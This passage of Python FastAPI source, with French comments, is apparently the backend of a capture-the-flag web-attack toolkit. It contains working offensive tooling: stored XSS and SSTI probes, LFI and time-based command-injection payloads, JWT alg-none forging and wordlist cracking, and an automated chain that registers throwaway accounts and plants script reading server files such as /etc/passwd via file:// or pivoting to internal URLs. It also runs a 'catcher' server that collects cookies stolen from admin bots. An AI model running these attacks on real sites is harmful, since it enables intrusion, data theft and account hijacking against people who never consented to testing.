    # submit_url EST l'action qui enregistre la valeur (cas courant, ex: GET
    # /save?name=...), la rejouer avec un payload vide revient à ÉCRASER ce
    # qu'on vient de stocker avant même d'avoir vérifié les autres pages --
    # bug vérifié en pratique (le marqueur stocké disparaissait
    # systématiquement avant le crawl, faux négatif garanti sur le cas même
    # qu'on cherche à détecter).

    for u in echo_urls:
        if u in seen_urls:
            continue
        r, _, _ = await web_tools.send_request(client, u, "GET", None, headers, cookie)
        _add("page indiquée (echo_urls)", r, u[:200])

    # la réponse à la soumission (souvent une confirmation sans liens utiles)
    # ne dit rien des pages du site -- on suit les liens de la page SOURCE
    # (où le champ a été repéré), récupérée séparément.
    if source_page:
        link_resp, _, _ = await web_tools.send_request(client, source_page, "GET", None, headers, cookie)
        if link_resp is not None:
            for u in _same_origin_links(link_resp.text, source_page):
                if u in seen_urls:
                    continue
                r, _, _ = await web_tools.send_request(client, u, "GET", None, headers, cookie)
                _add("lien du site", r, u[:200])

    origin = urllib.parse.urlparse(source_page or submit_url)
    root = f"{origin.scheme}://{origin.netloc}"
    for path in _SINK_GUESS_PATHS:
        u = root + path
        if u in seen_urls:
            continue
        r, _, _ = await web_tools.send_request(client, u, "GET", None, headers, cookie)
        if r is not None and r.status_code < 400:
            _add("page devinée", r, u[:200])

    return checked, resp0, None


@router.post("/xss/probe-stored")
async def xss_probe_stored(body: StoredXssProbeBody):
    """Teste une XSS STOCKÉE, pas seulement reflétée dans la réponse immédiate
    comme /xss/test -- voir _crawl_and_check pour le principe général."""
    marker = "xsscanary" + secrets.token_hex(4)
    payload = f"<svg onload=alert(1) data-m={marker}>{marker}</svg>"
    quoted = urllib.parse.quote(payload, safe="")
    url = body.url_template.replace("{PAYLOAD}", quoted)
    data = (body.data_template.replace("{PAYLOAD}", quoted)
            if body.data_template else None)

    def check(text: str) -> dict:
        unescaped = payload in text
        found = unescaped or marker in text
        context = None
        if found:
            idx = text.find(marker)
            context = text[max(0, idx - 60):idx + 60]
        return {"found": found, "unescaped": unescaped, "context": context}

    async with web_tools.make_client(body.via_caido) as client:
        checked, resp0, err0 = await _crawl_and_check(
            client, submit_url=url, submit_method=body.method, submit_data=data,
            headers=body.headers, cookie=body.cookie, source_page=body.source_page,
            echo_urls=body.echo_urls, check_fn=check, submit_payload=quoted,
        )
    if resp0 is None:
        raise HTTPException(400, f"soumission du payload échouée : {err0}")

    hit_unescaped = [c for c in checked if c.get("unescaped")]
    hit_escaped = [c for c in checked if c.get("found") and not c.get("unescaped")]
    if hit_unescaped:
        verdict = (
            "XSS STOCKÉE CONFIRMÉE : le payload ressort tel quel (non échappé) sur : "
            + ", ".join(c["url"] for c in hit_unescaped)
            + ". Réutilise ce point d'injection ; si la page concernée est un export PDF/impression, "
              "essaie la carte « XSS stockée -> lecture de fichier » plus bas pour lire un fichier "
              "côté serveur."
        )
    elif hit_escaped:
        verdict = (
            "Le champ est bien stocké et ressort sur : " + ", ".join(c["url"] for c in hit_escaped)
            + " -- mais échappé (HTML neutralisé). Pas exploitable tel quel ici ; essaie un autre "
              "contexte d'injection (attribut, JS, URL) ou un autre champ."
        )
    else:
        verdict = (
            "Pas retrouvé automatiquement (réponse immédiate + mêmes pages + liens du site + pages "
            "devinées). ÇA NE VEUT PAS DIRE QU'IL N'Y A PAS D'XSS : beaucoup de challenges n'affichent "
            "le champ stocké qu'après une action précise (export, génération de document, consultation "
            "par un admin/bot). Regarde les « sink_hints » renvoyés par « Analyser la page » (étape 1) "
            "et redonne-les en echo_urls, ou repère toi-même un lien/bouton export/pdf/imprimer/admin."
        )

    return {
        "marker": marker,
        "payload_used": payload,
        "verdict": verdict,
        "checked": checked,
    }


@router.post("/ssti/test")
async def ssti_test(body: ProbeBody):
    """Détecte uniquement la SSTI évaluée dans LA MÊME réponse. Comme pour
    xss/test, si ça ne trouve rien, essaie /ssti/probe-stored : un bio/commentaire
    stocké peut très bien n'être rendu par le moteur de template que sur une
    AUTRE page (panel admin qui affiche les profils, par ex.)."""
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for engine, payload in web_tools.SSTI_POLYGLOTS.items():
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie, payload=payload)
            hit = bool(resp and web_tools.SSTI_EXPECTED in resp.text)
            results.append({"engine": engine, "payload": payload, "evaluated": hit, "error": err})
    return {"results": results}


class StoredSstiProbeBody(BaseModel):
    url_template: str
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    source_page: str | None = None
    echo_urls: list[str] = []
    via_caido: bool = False


@router.post("/ssti/probe-stored")
async def ssti_probe_stored(body: StoredSstiProbeBody):
    """Comme /xss/probe-stored mais pour une SSTI stockée : essaie chaque
    polyglotte moteur par moteur (une soumission propre par moteur, pour ne
    pas mélanger les payloads) et revisite les mêmes pages à la recherche du
    résultat évalué (49 = 7*7). Même moteur de crawl que XSS stockée --
    _crawl_and_check -- donc même couverture (liens du site, pages devinées,
    echo_urls). NB : "49" peut en théorie apparaître par coïncidence dans une
    page non liée -- regarde le `context` renvoyé avant de conclure."""
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for engine, tmpl in web_tools.SSTI_POLYGLOTS.items():
            quoted = urllib.parse.quote(tmpl, safe="")
            url = body.url_template.replace("{PAYLOAD}", quoted)
            data = (body.data_template.replace("{PAYLOAD}", quoted)
                    if body.data_template else None)

            def check(text: str) -> dict:
                hit = web_tools.SSTI_EXPECTED in text
                context = None
                if hit:
                    idx = text.find(web_tools.SSTI_EXPECTED)
                    context = text[max(0, idx - 60):idx + 60]
                return {"found": hit, "context": context}

            checked, resp0, err0 = await _crawl_and_check(
                client, submit_url=url, submit_method=body.method, submit_data=data,
                headers=body.headers, cookie=body.cookie, source_page=body.source_page,
                echo_urls=body.echo_urls, check_fn=check, submit_payload=quoted,
            )
            hit_pages = [c["url"] for c in checked if c.get("found")]
            results.append({"engine": engine, "payload": tmpl, "hit_pages": hit_pages,
                             "submit_error": err0, "checked": checked})

    overall_hits = [r for r in results if r["hit_pages"]]
    if overall_hits:
        verdict = ("SSTI STOCKÉE probable avec : "
                   + "; ".join(f"{r['engine']} (sur {', '.join(r['hit_pages'])})" for r in overall_hits)
                   + " -- vérifie le `context` de chaque page avant de conclure (coïncidence possible).")
    else:
        verdict = ("Pas de résultat évalué (49) retrouvé sur les pages vérifiées, pour aucun moteur. "
                   "Comme pour XSS, ça ne garantit pas l'absence de SSTI stockée si la page de rendu "
                   "n'a pas été devinée -- ajoute-la en echo_urls.")

    return {"verdict": verdict, "results": results}


@router.post("/lfi/test")
async def lfi_test(body: ProbeBody):
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for payload in web_tools.LFI_PAYLOADS:
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie, payload=payload)
            hits = [m for m in web_tools.LFI_MARKERS if resp and m in resp.text]
            results.append({"payload": payload, "markers_found": hits, "error": err})
    return {"results": results}


class CmdiBody(ProbeBody):
    delay: float = 3.0
    base: str = "127.0.0.1"  # valeur légitime devant l'injection (ex: ping/host, chemin...)
    # beaucoup de points d'injection de commande valident/utilisent la valeur
    # (ex: "ping -c3 <ip>") et un payload seul sans préfixe valide ("; sleep 3")
    # échoue silencieusement avant même d'atteindre l'exec -- vérifié en
    # pratique sur root-me web-serveur/ch54 ("; sleep 3" seul: 0.02s, aucune
    # injection ; "127.0.0.1; sleep 3": +3s, injection confirmée).


@router.post("/cmdi/test")
async def cmdi_test(body: CmdiBody):
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        # ligne de base (valeur légitime seule, sans injection) pour comparer les temps
        base_url = body.url_template.replace("{PAYLOAD}", body.base)
        _, baseline, _ = await web_tools.send_request(client, base_url, body.method,
                                                        body.data_template.replace("{PAYLOAD}", body.base) if body.data_template else None,
                                                        body.headers, body.cookie, payload=body.base)
        for tmpl in web_tools.CMDI_PAYLOADS_TIME:
            payload = body.base + tmpl.format(d=int(body.delay))
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie,
                                                                timeout=body.delay + 10, payload=payload)
            likely = elapsed > baseline + body.delay * 0.7
            results.append({"payload": payload, "elapsed": elapsed, "baseline": baseline,
                             "likely_vulnerable": likely, "error": err})
    return {"results": results}


@router.get("/nosqli/payloads")
def nosqli_payloads():
    return {"payloads": web_tools.NOSQLI_PAYLOADS}


# ── JWT ──────────────────────────────────────────────────────────────
class JwtBody(BaseModel):
    token: str


@router.post("/jwt/decode")
def jwt_decode(body: JwtBody):
    try:
        return web_tools.jwt_decode(body.token)
    except Exception as e:
        raise HTTPException(400, str(e))


class JwtForgeBody(BaseModel):
    payload: dict


@router.post("/jwt/forge-alg-none")
def jwt_forge_alg_none(body: JwtForgeBody):
    return {"token": web_tools.jwt_forge_alg_none(body.payload)}


class JwtCrackBody(BaseModel):
    token: str
    wordlist: str | None = None


@router.post("/jwt/crack")
def jwt_crack(body: JwtCrackBody):
    wl = body.wordlist or find_rockyou()
    if not wl:
        raise HTTPException(409, "aucune wordlist trouvée (rockyou.txt absent)")
    try:
        return web_tools.jwt_crack_hs256(body.token, wl)
    except Exception as e:
        raise HTTPException(400, str(e))


# ── Pont Caido ───────────────────────────────────────────────────────────
# Intégration par PROXY HTTP(S) : c'est ainsi que Caido est conçu pour
# recevoir du trafic d'un outil externe (comme Burp). On lit son adresse
# d'écoute réelle dans sa base de config locale (toujours exacte, même si
# changée dans ses paramètres), et on y fait passer les requêtes.
@router.get("/caido/status")
async def caido_status():
    address = caido_integration.get_caido_address()
    reachable = await caido_integration.wait_reachable(timeout_seconds=0.1, interval=0.1)
    return {
        "reachable": reachable,
        "address": address,
        "running_process": caido_integration.is_running(),
        "hint": None if reachable else (
            "Caido tourne mais aucun projet n'est ouvert : ouvre/crée un projet dans sa "
            "fenêtre pour que son proxy démarre." if caido_integration.is_running()
            else "Caido n'est pas lancé — clique « Lier Caido » pour l'ouvrir."
        ),
    }


@router.post("/caido/launch")
async def caido_launch():
    """Lance Caido s'il n'est pas déjà ouvert, puis attend que son proxy
    réponde (jusqu'à ~20s). S'il reste injoignable, c'est très probablement
    qu'aucun projet n'est encore ouvert dans sa fenêtre (étape manuelle,
    une seule fois) — le message le signale clairement plutôt que d'échouer
    silencieusement."""
    already_running = caido_integration.is_running()
    launched = caido_integration.launch() if not already_running else True
    if not launched:
        raise HTTPException(409, "impossible de lancer Caido (binaire introuvable ?)")
    reachable = await caido_integration.wait_reachable(timeout_seconds=20, interval=1.5)
    return {
        "launched": not already_running,
        "already_running": already_running,
        "reachable": reachable,
        "address": caido_integration.get_caido_address(),
        "hint": None if reachable else
                "La fenêtre Caido est ouverte : choisis ou crée un projet dedans pour "
                "démarrer son proxy, puis clique à nouveau sur « Lier Caido ».",
    }


class CaidoSendBody(BaseModel):
    url: str
    method: str = "GET"


@router.post("/caido/send")
async def caido_send(body: CaidoSendBody):
    """Envoie une requête à travers le proxy Caido pour qu'elle apparaisse
    dans son HTTP History."""
    async with web_tools.make_client(via_caido=True) as client:
        resp, elapsed, err = await web_tools.send_request(client, body.url, body.method)
    if err:
        raise HTTPException(502, f"échec via le proxy Caido ({caido_integration.get_caido_proxy_url()}): {err}")
    return {"via": "caido", "proxy": caido_integration.get_caido_proxy_url(),
            "status_code": resp.status_code, "elapsed": elapsed,
            "headers": dict(resp.headers), "body_preview": resp.text[:2000]}


# ── XSS stockée -> lecture de fichier local / SSRF (wkhtmltopdf & co) ────
# Technique générale : un champ stocké (profil, nom, signature...) se
# retrouve injecté SANS échappement dans un document généré côté serveur
# (export PDF, rapport, badge...) par un moteur qui a accès au réseau/disque
# local (wkhtmltopdf avec enable-local-file-access, par ex). Le payload
# s'exécute donc côté SERVEUR au moment du rendu, pas dans le navigateur --
# vérifié en pratique sur root-me web-serveur "What Side" (lecture de
# /etc/passwd et du flag via une XHR synchrone vers file://).
_XSS_FILEREAD_JS = """<div id="xss-pdf-out">no-result</div><script>
try {{
  var x = new XMLHttpRequest();
  x.open("GET", {target_js}, false);
  x.send(null);
  document.getElementById("xss-pdf-out").innerText = "STATUS:" + x.status + "|LEN:" + x.responseText.length + "|DATA:" + x.responseText;
}} catch(e) {{
  document.getElementById("xss-pdf-out").innerText = "ERR:" + e.message;
}}
</script>"""


def _build_xss_chain_payload(lfi_path: str | None, ssrf_url: str | None) -> str:
    import json as _json
    if lfi_path:
        target = "file://" + lfi_path if not lfi_path.startswith("file://") else lfi_path
        return _XSS_FILEREAD_JS.format(target_js=_json.dumps(target))
    # SSRF vers une URL http(s) : une XHR synchrone cross-origin est souvent
    # bloquée par le moteur (CORS), alors qu'un <iframe> affiche la page
    # cible visuellement dans le PDF généré, sans dépendre du JS -- plus
    # fiable pour ce cas, vérifié avec une cible http://127.0.0.1/ réelle.
    return f'<iframe src="{ssrf_url}" width="800" height="1000" style="border:2px solid red"></iframe>'


class XssChainStep(BaseModel):
    method: str = "POST"
    url: str
    data: str | None = None


class XssChainBody(BaseModel):
    steps: list[XssChainStep]
    lfi_path: str | None = None   # ex: /etc/passwd, /flag.txt
    ssrf_url: str | None = None   # ex: http://127.0.0.1/admin
    via_caido: bool = False


def _finalize_chain_result(last_resp: httpx.Response | None, payload: str, results: list[dict]) -> dict:
    """Commun à la chaîne manuelle et à la découverte automatique : convertit
    la dernière réponse (PDF ou HTML) en texte et cherche le contenu lu / un
    flag dedans."""
    if last_resp is None:
        raise HTTPException(400, "aucune réponse reçue -- vérifie les URLs des étapes")

    raw = last_resp.content
    content_type = last_resp.headers.get("content-type", "")
    extracted = None
    if raw[:4] == b"%PDF" or "pdf" in content_type:
        import tempfile
        with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
            f.write(raw)
            tmp_path = f.name
        try:
            if tool_available("pdftotext"):
                r = run_cmd(["pdftotext", "-layout", tmp_path, "-"], timeout=20)
                extracted = r.stdout
        finally:
            Path(tmp_path).unlink(missing_ok=True)
    else:
        extracted = last_resp.text

    extracted = extracted or ""
    found = web_tools.find_flag_hints(extracted)
    flags = found["flags"]
    xhr_match = re.search(r"STATUS:(-?\d+)\|LEN:(\d+)\|DATA:(.*)", extracted, re.S)

    if flags:
        verdict = f"Flag trouvé : {flags[0]}"
    elif found["hints"]:
        verdict = "Indice trouvé dans le contenu lu : " + " / ".join(found["hints"])
    elif xhr_match:
        status, length, data_read = xhr_match.groups()
        if status == "0" and int(length) > 0:
            verdict = f"Lecture réussie ({length} octets) -- regarde file_content/extracted_text."
        else:
            verdict = (f"La requête s'est faite (status {status}) mais sans contenu lisible -- "
                       "chemin inexistant, accès refusé, ou le champ n'est en fait pas injectable.")
    else:
        verdict = "Pas de flag ni de résultat de lecture détecté automatiquement -- regarde extracted_text en entier."

    return {
        "verdict": verdict,
        "payload_used": payload,
        "steps": results,
        "flag_candidates": flags,
        "hints": found["hints"],
        "file_content": xhr_match.group(3) if xhr_match else None,
        "extracted_text": extracted[:5000],
    }


@router.post("/xss-chain-read")
async def xss_chain_read(body: XssChainBody):
    """Rejoue une suite de requêtes (ex: inscription avec le payload dans un
    champ de profil, connexion, déclenchement de l'export) en gardant les
    cookies d'une étape à l'autre, puis analyse la dernière réponse (PDF ou
    HTML) à la recherche du contenu lu et d'un flag."""
    if not body.lfi_path and not body.ssrf_url:
        raise HTTPException(400, "donne lfi_path (lecture d'un fichier local) ou ssrf_url (requête serveur vers une autre cible)")
    if not body.steps:
        raise HTTPException(400, "au moins une étape -- ex: inscription avec {XSS_PAYLOAD} dans un champ, puis génération du document")
    payload = _build_xss_chain_payload(body.lfi_path, body.ssrf_url)
    # le payload contient &, =, quotes, retours à la ligne -- il doit être
    # encodé en query-string avant d'atterrir dans une URL ou un corps
    # x-www-form-urlencoded, sinon il casse les autres champs de la requête
    # (vérifié : sans ça, "firstname=<script>...&..." tronque le champ au
    # premier "&" du payload et le script n'est jamais stocké en entier).
    payload_encoded = urllib.parse.quote_plus(payload)

    results = []
    last_resp = None
    async with web_tools.make_client(body.via_caido) as client:
        for step in body.steps:
            url = step.url.replace("{XSS_PAYLOAD}", payload_encoded)
            data = step.data.replace("{XSS_PAYLOAD}", payload_encoded) if step.data else None
            resp, elapsed, err = await web_tools.send_request(client, url, step.method, data, None, None)
            results.append({"url": url[:200], "status": resp.status_code if resp else None, "error": err})
            if resp is not None:
                last_resp = resp

    return _finalize_chain_result(last_resp, payload, results)


_PASSWORD_FIELD_RE = re.compile(r"pass|mdp|pwd", re.I)
_LOGINLIKE_FIELD_RE = re.compile(r"login|user|email|courriel|pseudo|identifiant|username", re.I)
_AUTH_GUESS_PATHS = [
    "/signup.php", "/register.php", "/inscription.php", "/signup", "/register",
    "/account/register", "/join", "/create-account", "/login.php", "/connexion.php",
    "/signin.php", "/login", "/signin", "/account/login", "/auth/login",
]


async def _fetch_forms(client: httpx.AsyncClient, url: str) -> list[dict]:
    """GET une page, parse ses <form>, et résout leur action en URL absolue
    -- sans ça une action relative ("index.php", "") finit par pointer sur
    la mauvaise page une fois rejouée hors contexte."""
    resp, _, _ = await web_tools.send_request(client, url, "GET", None, None, None)
    if resp is None:
        return []
    parser = _FormParser()
    parser.feed(resp.text)
    return [
        {"action": urllib.parse.urljoin(url, f["action"] or url), "method": f["method"],
         "inputs": f["inputs"], "page_url": url}
        for f in parser.forms
    ]


def _build_form_data(form: dict, overrides: dict[str, str]) -> str:
    """overrides : valeurs déjà encodées (quote_plus) à poser telles
    quelles -- le payload XSS doit garder EXACTEMENT son encodage, pas être
    ré-encodé par dessus."""
    parts = []
    for i in form["inputs"]:
        name = i["name"]
        if name in overrides:
            parts.append(f"{urllib.parse.quote_plus(name)}={overrides[name]}")
        elif (i.get("type") or "text").lower() not in _SKIP_INPUT_TYPES:
            parts.append(f"{urllib.parse.quote_plus(name)}={urllib.parse.quote_plus(i.get('value') or 'test')}")
    return "&".join(parts)


class XssChainAutoBody(BaseModel):
    url: str  # page où le champ stocké doit ressortir (ex: generate.php, export, profil)
    lfi_path: str | None = None
    ssrf_url: str | None = None
    via_caido: bool = False


@router.post("/xss-chain-auto")
async def xss_chain_auto(body: XssChainAutoBody):
    """Comme xss-chain-read, mais sans écrire les étapes à la main : crawle
    le site pour trouver tout seul le formulaire d'inscription (le plus
    riche en champs avec un mot de passe), celui de connexion, remplit un
    compte jetable, place le payload dans le premier champ "profil" trouvé
    (ni login ni mot de passe) -- sur le formulaire d'inscription lui-même,
    ou sinon sur une page de modification de profil séparée trouvée après
    connexion -- puis déclenche le formulaire de la page `url` donnée (ou
    la recharge en GET si elle n'a pas de formulaire)."""
    if not body.lfi_path and not body.ssrf_url:
        raise HTTPException(400, "donne lfi_path ou ssrf_url")

    async with web_tools.make_client(body.via_caido) as client:
        sink_forms = await _fetch_forms(client, body.url)
        sink_form = sink_forms[0] if sink_forms else None

        resp0, _, _ = await web_tools.send_request(client, body.url, "GET", None, None, None)
        origin = urllib.parse.urlparse(body.url)
        root = f"{origin.scheme}://{origin.netloc}"
        candidate_urls = []
        if resp0 is not None:
            candidate_urls += _same_origin_links(resp0.text, body.url)
        candidate_urls += [root + p for p in _AUTH_GUESS_PATHS]

        all_forms = list(sink_forms)
        checked = {body.url}
        for cu in candidate_urls:
            if cu in checked:
                continue
            checked.add(cu)
            all_forms += await _fetch_forms(client, cu)
            auth_like = [f for f in all_forms if any(_PASSWORD_FIELD_RE.search(i["name"]) for i in f["inputs"])]
            if len({f["page_url"] for f in auth_like}) >= 2:
                break  # inscription ET connexion trouvées sur 2 pages distinctes -- inutile de continuer

        auth_forms = [f for f in all_forms if any(_PASSWORD_FIELD_RE.search(i["name"]) for i in f["inputs"])]
        distinct_pages = {f["page_url"] for f in auth_forms}
        if len(distinct_pages) < 2:
            raise HTTPException(
                400,
                "pas trouvé 2 formulaires distincts avec un champ mot de passe (inscription + connexion) en "
                "crawlant la page et les chemins courants -- ce site ne suit peut-être pas ce schéma classique, "
                "utilise la chaîne manuelle ci-dessus (tu peux copier les URLs/champs vus dans Analyser la page).",
            )
        auth_forms.sort(key=lambda f: len(f["inputs"]), reverse=True)
        signup_form = auth_forms[0]
        login_form = next(f for f in auth_forms if f["page_url"] != signup_form["page_url"])

        def _find_profile_field(form: dict) -> str | None:
            return next(
                (i["name"] for i in form["inputs"]
                 if (i.get("type") or "text").lower() not in _SKIP_INPUT_TYPES
                 and not _PASSWORD_FIELD_RE.search(i["name"]) and not _LOGINLIKE_FIELD_RE.search(i["name"])),
                None,
            )

        profile_field = _find_profile_field(signup_form)

        payload = _build_xss_chain_payload(body.lfi_path, body.ssrf_url)
        payload_encoded = urllib.parse.quote_plus(payload)
        login_val = "bot" + secrets.token_hex(4)
        pass_val = "Aa1!" + secrets.token_hex(4)

        def _login_pass_overrides(form: dict) -> dict[str, str]:
            o: dict[str, str] = {}
            login_f = next((i["name"] for i in form["inputs"]
                             if _LOGINLIKE_FIELD_RE.search(i["name"]) and not _PASSWORD_FIELD_RE.search(i["name"])), None)
            pass_f = next((i["name"] for i in form["inputs"] if _PASSWORD_FIELD_RE.search(i["name"])), None)
            if login_f:
                o[login_f] = urllib.parse.quote_plus(login_val)
            if pass_f:
                o[pass_f] = urllib.parse.quote_plus(pass_val)
            return o

        signup_overrides = _login_pass_overrides(signup_form)
        if profile_field:
            signup_overrides[profile_field] = payload_encoded
        login_overrides = _login_pass_overrides(login_form)

        results = []

        async def _submit(form: dict, data_qs: str):
            if form["method"] == "GET":
                sep = "&" if "?" in form["action"] else "?"
                full_url = form["action"] + sep + data_qs
                resp, _, err = await web_tools.send_request(client, full_url, "GET", None, None, None)
                results.append({"url": full_url[:200], "status": resp.status_code if resp else None, "error": err})
            else:
                resp, _, err = await web_tools.send_request(client, form["action"], "POST", data_qs, None, None)
                results.append({"url": form["action"][:200], "status": resp.status_code if resp else None, "error": err})
            return resp

        await _submit(signup_form, _build_form_data(signup_form, signup_overrides))
        await _submit(login_form, _build_form_data(login_form, login_overrides))

        profile_form = None
        if profile_field is None:
            # l'inscription n'a que login+mdp -- très courant que le champ
            # "profil" (nom, bio, signature...) soit en fait sur une page à
            # part ("modifier mon profil"), visible seulement une fois
            # connecté : on cherche maintenant, avec la session de connexion
            # déjà établie, au lieu d'abandonner tout de suite.
            resp_home, _, _ = await web_tools.send_request(client, body.url, "GET", None, None, None)
            post_login_urls = set(candidate_urls)
            post_login_urls.update(root + p for p in _SINK_GUESS_PATHS)
            if resp_home is not None:
                post_login_urls.update(_same_origin_links(resp_home.text, body.url))
            resp_root, _, _ = await web_tools.send_request(client, root, "GET", None, None, None)
            if resp_root is not None:
                post_login_urls.update(_same_origin_links(resp_root.text, root))
            excluded = {signup_form["page_url"], login_form["page_url"], body.url}
            for cu in post_login_urls:
                if cu in excluded:
                    continue
                for f in await _fetch_forms(client, cu):
                    field = _find_profile_field(f)
                    if field:
                        profile_form, profile_field = f, field
                        break
                if profile_form:
                    break
            if profile_form is not None:
                await _submit(profile_form, _build_form_data(profile_form, {profile_field: payload_encoded}))
            else:
                raise HTTPException(
                    400,
                    f"formulaire d'inscription trouvé ({signup_form['action']}) mais aucun champ \"profil\" "
                    "dedans, et aucune page séparée de modification de profil trouvée après connexion -- "
                    "utilise la chaîne manuelle ci-dessus.",
                )

        if sink_form is not None:
            last_resp = await _submit(sink_form, _build_form_data(sink_form, {}))
        else:
            last_resp, _, err = await web_tools.send_request(client, body.url, "GET", None, None, None)
            results.append({"url": body.url[:200], "status": last_resp.status_code if last_resp else None, "error": err})

    out = _finalize_chain_result(last_resp, payload, results)
    out["discovery"] = {
        "signup_form": {"action": signup_form["action"], "method": signup_form["method"]},
        "profile_form": ({"action": profile_form["action"], "method": profile_form["method"], "profile_field_used": profile_field}
                          if profile_form else {"note": "champ profil pris directement dans le formulaire d'inscription",
                                                 "profile_field_used": profile_field}),
        "login_form": {"action": login_form["action"], "method": login_form["method"]},
        "sink_form": ({"action": sink_form["action"], "method": sink_form["method"]} if sink_form
                       else {"note": "pas de formulaire sur cette page -- relue en GET après connexion"}),
        "generated_login": login_val,
    }
    return out


# ── Catcher : XSS vers bot admin / exfiltration (cookie, SSRF...) ─────────
# Beaucoup de challenges XSS en CTF ne passent pas par un export PDF mais
# par un "bot admin" qui visite une URL qu'on lui signale -- il faut alors
# un endpoit qui RECOIT la requête du bot (cookie volé, requête SSRF...),
# pas juste une sonde de réflexion. Limite assumée : ça ne marche tel quel
# que si la cible peut atteindre cette machine (réseau local, ou un tunnel
# ngrok/serveo pointé dessus pour une cible distante) -- inventer un service
# de tunnel public serait trompeur, donc ce n'est pas automatisé plus loin.
_CATCHERS: dict[str, dict] = {}


class _CatcherHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _capture(self, method: str):
        cid = self.server.catcher_id  # type: ignore[attr-defined]
        length = int(self.headers.get("Content-Length", 0) or 0)
        body = self.rfile.read(length).decode(errors="replace") if length else ""
        hit = {
            "time": time.time(), "method": method, "path": self.path,
            "client": self.client_address[0], "headers": dict(self.headers.items()), "body": body,
        }
        _CATCHERS.get(cid, {}).setdefault("hits", []).append(hit)
        resp = b"ok"
        self.send_response(200)
        self.send_header("Content-Length", str(len(resp)))
        self.end_headers()
        self.wfile.write(resp)

    def do_GET(self):
        self._capture("GET")

    def do_POST(self):
        self._capture("POST")


class _CatcherServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


@router.post("/catcher/start")
def catcher_start():
    """Démarre un petit serveur local qui enregistre toute requête reçue --
    sert de cible pour un payload XSS/SSRF qui doit "appeler chez soi"
    (exfiltration de cookie, requête d'un bot admin...). Ne marche tel quel
    que si la cible peut atteindre cette machine (réseau local) ; pour une
    cible distante, pointe un tunnel (ngrok, serveo...) vers le port renvoyé
    et donne SON URL publique comme URL à signaler -- /catcher/poll marche
    pareil quel que soit le chemin suivi par la requête."""
    cid = secrets.token_hex(6)
    srv = _CatcherServer(("0.0.0.0", 0), _CatcherHandler)
    srv.catcher_id = cid  # type: ignore[attr-defined]
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    _CATCHERS[cid] = {"server": srv, "thread": t, "port": port, "hits": []}
    return {
        "catcher_id": cid,
        "local_url": f"http://127.0.0.1:{port}/",
        "note": (f"Marche tel quel seulement si la cible peut atteindre cette machine (réseau local, "
                 f"même hôte). Pour une cible distante (root-me, CTF en ligne), lance un tunnel vers ce "
                 f"port (ex: ngrok http {port}) et utilise SON url publique comme URL à signaler -- "
                 "garde ce catcher_id pour vérifier les requêtes reçues ensuite."),
    }


class CatcherIdBody(BaseModel):
    catcher_id: str


@router.post("/catcher/poll")
def catcher_poll(body: CatcherIdBody):
    """Renvoie toutes les requêtes reçues par ce catcher jusqu'ici (cookie
    volé dans les en-têtes/le corps, IP du visiteur...)."""
    c = _CATCHERS.get(body.catcher_id)
    if c is None:
        raise HTTPException(404, "catcher inconnu ou déjà arrêté")
    return {"hits": c["hits"], "count": len(c["hits"])}


@router.post("/catcher/stop")
def catcher_stop(body: CatcherIdBody):
    c = _CATCHERS.pop(body.catcher_id, None)
    if c is None:
        raise HTTPException(404, "catcher inconnu ou déjà arrêté")
    c["server"].shutdown()
    return {"stopped": True, "hits_captured": len(c["hits"])}


# ── Proxy local de navigation ─────────────────────────────────────────
# Sert n'importe quelle cible à travers NOTRE origine : rend possible de
# cliquer DANS la page affichée pour désigner un champ/un lien (impossible
# sur un iframe pointant directement sur une autre origine, restriction du
# navigateur -- cf. web_tools.rewrite_html_for_proxy pour la réécriture et
# le script injecté). L'iframe cliente le charge en sandbox="allow-scripts
# allow-forms" (sans allow-same-origin) : la page proxyée peut exécuter du
# JS et soumettre des formulaires mais n'est jamais considérée "même
# origine" que le reste de l'appli -- une cible malveillante ne peut donc
# pas appeler nos propres endpoints /api/... avec les cookies/le contexte
# de l'appli (le navigateur bloque ce fetch en CORS, aucune politique CORS
# permissive n'étant renvoyée par le serveur pour cette origine opaque).
@router.api_route("/proxy", methods=["GET", "POST"])
async def web_proxy(request: Request):
    target = request.query_params.get("url")
    if not target:
        raise HTTPException(400, "paramètre url manquant")
    parsed = urllib.parse.urlparse(target)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise HTTPException(400, "url cible invalide")
    origin = f"{parsed.scheme}://{parsed.netloc}"
    ns = web_tools.proxy_cookie_namespace(origin)

    incoming_cookie = request.headers.get("cookie", "")
    upstream_cookie = web_tools.unnamespace_cookie_header(incoming_cookie, ns) if incoming_cookie else None

    body = await request.body()
    fwd_headers = {k: v for k, v in request.headers.items() if k.lower() not in web_tools.PROXY_SKIP_REQUEST_HEADERS}
    if upstream_cookie:
        fwd_headers["cookie"] = upstream_cookie

    async with web_tools.make_client(False, timeout=20) as client:
        try:
            resp = await client.request(request.method, target, content=body or None, headers=fwd_headers)
        except Exception as e:
            raise HTTPException(502, f"impossible d'atteindre la cible : {e}")

    final_url = str(resp.url)
    ctype = resp.headers.get("content-type", "")
    if "text/html" in ctype:
        rewritten = web_tools.rewrite_html_for_proxy(resp.text, final_url)
        content = rewritten.encode(resp.encoding or "utf-8", errors="replace")
    elif "text/css" in ctype:
        rewritten = web_tools.rewrite_css_urls_for_proxy(resp.text, final_url)
        content = rewritten.encode(resp.encoding or "utf-8", errors="replace")
    else:
        content = resp.content

    out_headers = {}
    set_cookies = []
    for name_b, value_b in resp.headers.raw:
